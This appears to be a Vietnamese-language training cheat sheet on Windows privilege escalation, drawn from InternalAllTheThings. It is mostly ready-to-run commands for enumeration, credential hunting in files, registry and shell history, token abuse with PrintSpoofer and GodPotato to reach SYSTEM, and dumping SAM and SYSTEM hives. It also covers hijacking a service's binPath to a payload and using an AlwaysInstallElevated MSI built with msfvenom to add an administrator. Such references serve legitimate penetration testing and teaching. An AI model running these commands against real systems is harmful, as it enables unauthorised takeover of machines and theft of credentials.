# Cheatsheet — Leo quyền Windows

> Tra nhanh. Chưa hiểu vì sao? → [bài học Leo quyền Windows](/windows-privesc/). Nguồn: [InternalAllTheThings](https://github.com/swisskyrepo/InternalAllTheThings/blob/main/docs/redteam/escalation/windows-privilege-escalation.md).

## Liệt kê nhanh

```powershell
whoami /priv                 # QUAN TRỌNG NHẤT: quyền đặc biệt
whoami /groups               # nhóm + integrity level
systeminfo                   # phiên bản, hotfix
ipconfig /all; netstat -ano  # mạng, dịch vụ nghe
```

Tự động:

```powershell
.\winPEASx64.exe
.\Seatbelt.exe -group=all
powershell -ep bypass; Import-Module .\PowerUp.ps1; Invoke-AllChecks
```

## Săn mật khẩu

```powershell
findstr /si password *.xml *.ini *.config *.txt 2>nul
type C:\Windows\Panther\Unattend.xml 2>nul
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query HKCU /f password /t REG_SZ /s
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

## Token đặc quyền (SeImpersonate → SYSTEM)

```powershell
whoami /priv | findstr /i impersonate
# PrintSpoofer:
.\PrintSpoofer64.exe -i -c cmd
# GodPotato (Windows hiện đại):
.\GodPotato-NET4.exe -cmd "cmd /c whoami"
# SeBackup → dump hash:
reg save HKLM\SAM C:\Temp\SAM & reg save HKLM\SYSTEM C:\Temp\SYSTEM
#   → secretsdump.py -sam SAM -system SYSTEM LOCAL
```

## Dịch vụ cấu hình sai

```powershell
accesschk.exe /accepteula -uwcqv %USERNAME% *          # quyền trên service
# đổi binPath:
sc.exe config <Svc> binPath= "C:\Windows\Temp\rev.exe"
sc.exe stop <Svc> & sc.exe start <Svc>
# unquoted path:
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\" | findstr /i /v """"
# PowerUp:
Invoke-ServiceAbuse -Name '<Svc>' -UserName 'domain\you'
```

## Registry & MSI

```powershell
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# nếu cả hai = 0x1:
msfvenom -p windows/x64/exec CMD="net localgroup administrators you /add" -f msi -o eo.msi
msiexec /quiet /qn /i C:\Windows\Temp\eo.msi
```

## UAC / integrity

```powershell
whoami /groups | findstr /i "Label"     # Medium = bị lọc; High = đầy đủ
# ưu tiên đăng nhập qua WinRM/PsExec với creds admin thay vì bypass cục bộ
```
